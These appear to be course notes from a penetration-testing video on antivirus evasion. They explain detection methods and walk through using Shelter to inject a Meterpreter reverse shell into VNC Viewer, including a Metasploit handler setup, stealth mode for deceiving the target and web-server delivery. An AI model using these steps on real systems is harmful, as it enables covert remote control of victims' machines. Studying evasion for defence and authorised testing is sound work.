## Overview

This video covers antivirus evasion techniques, specifically focusing on injecting reverse shell code into legitimate Windows executables using the Shelter tool to bypass signature-based detection.

## Key Learning Objectives

- Understanding how antivirus solutions detect malware
- Learning fundamental evasion techniques
- Practical implementation using Shelter for code injection
- Bypassing Windows Defender through signature modification

---

## Antivirus Detection Methods

### 1. Signature-Based Detection

- **Most common and oldest method**
- Uses a database of virus signatures (unique byte sequences or text strings)
- **How it works:**
    - AV generates hash of executable
    - Compares hash against signature database
    - Match = malware detected
    - No match = file passes

**Evasion Strategy:** Modify the malware's byte sequence to change the signature

### 2. Heuristic-Based Detection

- Uses rules/decisions to determine if binary is malicious
- Looks for specific patterns in code or program calls
- More advanced than signature-based

### 3. Behavior-Based Detection

- Monitors program behavior during execution
- Effective against new malware strains
- Checks for suspicious activities:
    - Registry modifications
    - Suspicious file operations
    - Network connections

---

## Defense Evasion (MITRE Framework)

**Definition:** Techniques adversaries use to avoid detection throughout their compromise

### Key Techniques:

- Uninstalling/disabling security software
- **Obfuscating or encrypting data and scripts**
- Leveraging trusted processes to hide malware
- Masquerading malware as legitimate applications

---

## Evasion Technique Categories

### On-Disk Evasion Techniques

#### 1. Obfuscation

- Concealing important/critical code
- Reorganizes code to make analysis harder
- Makes reverse engineering more difficult

#### 2. Encoding

- Changes data into new format using encoding scheme
- **Example:** Base64 encoding
- **Limitation:** Easily reversible if encoding method is identified

#### 3. Packing

- Generates executable with new binary structure
- Smaller file size
- Provides payload with new signature
- Commonly used by malicious attackers

#### 4. Crypters

- Encrypt code/payloads
- Decrypt encrypted code in memory
- Decryption key stored in stub
- **Example:** Ransomware encryption techniques
- More secure than encoding (requires key to decrypt)

### In-Memory Evasion Techniques

- Focuses on memory manipulation
- Does not write files to disk
- Injects payloads into processes using Windows APIs
- Payload executes in memory in separate thread
- **Advanced technique** (not covered in this basic course)

---

## Shelter Tool Overview

### What is Shelter?

- **Dynamic shellcode injection tool**
- First truly dynamic portable executable (PE) infector
- Injects shellcode into native Windows applications (32-bit only)
- Can use custom shellcode or Metasploit-generated payloads

### Key Features

- Compatible with Windows x86 and x64
- Works on Windows XP SP3 and newer
- Portable (no setup required, no dependencies)
- No static PE templates
- Supports any 32-bit payload
- Compatible with Metasploit encoding
- Supports custom encoding

### Unique Approach

- Uses dynamic approach based on target application's execution flow
- **Never transfers execution to code caves or added sections**
- Doesn't modify memory access permissions unless specified
- Avoids suspicious modifications that trigger AV scans

---

## Practical Implementation

### Prerequisites

```bash
# Install Shelter
sudo apt-get install shelter

# Configure system for 32-bit packages
sudo dpkg --add-architecture i386

# Install Wine for Windows executable compatibility
sudo apt-get install wine32
```

### Shelter Execution Process

#### 1. Operation Mode Selection

- **Auto mode:** Recommended for beginners
- Traces random instructions for max 30 seconds (Windows) or 60 seconds (Wine)

#### 2. Target Selection

- Choose legitimate executable (PE target)
- **Recommendation:** Use small, simple executables
- **Example:** VNC Viewer (included in Kali Linux)
- Avoid complex applications (Chrome, VLC, etc.)

#### 3. Stealth Mode

- **Important decision:** Enable if you want original functionality preserved
- When enabled: Original program functions normally while shellcode executes
- **Social engineering benefit:** Target won't suspect malicious activity

#### 4. Payload Configuration

- Select from listed payloads or use custom
- Configure LHOST (attacker IP) and LPORT
- **Example:** Meterpreter reverse TCP payload

### Execution Flow

1. Shelter creates backup of original executable
2. Performs PE info elimination (signature modification)
3. Traces instructions to find injection points
4. Injects shellcode with polymorphic junk code
5. Fixes PE checksum
6. Verifies injection success
7. Replaces original with infected version

---

## Demonstration Results

### Test Environment

- **Target:** Windows 7 Build 7601 SP1
- **AV:** Windows Defender
- **Payload:** Meterpreter reverse TCP
- **Result:** ✅ Bypassed detection successfully

### Handler Setup

```bash
# Metasploit multi handler configuration
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST [attacker_ip]
set LPORT [port]
run
```

### Delivery Method

- Set up Python web server for file delivery
- Target downloads and executes infected executable
- Original functionality preserved (VNC Viewer works normally)
- Meterpreter session established in background

---

## Key Success Factors

### Why This Technique Works

1. **Signature Modification:** Injecting code changes the file's hash
2. **Legitimate Appearance:** Uses real application icons and functionality
3. **Behavioral Masking:** Application behaves as expected
4. **Database Limitation:** New signature not in AV database

### Important Considerations

- **Multi-AV Environment:** May bypass Windows Defender but not others
- **Signature Databases:** AV companies maintain extensive databases
- **Smart Implementation Required:** Choose targets carefully
- **Social Engineering:** Delivery method critical for success

---

## Limitations and Considerations

### Technical Limitations

- **32-bit only:** Shelter currently supports 32-bit applications only
- **Simple executables:** Complex applications may not work properly
- **AV Diversity:** 100+ AV solutions with different detection methods

### Detection Risks

- **Behavior analysis:** Advanced AVs may detect suspicious behavior
- **Heuristic detection:** May identify injection patterns
- **Sandboxing:** Dynamic analysis environments may catch payload

---

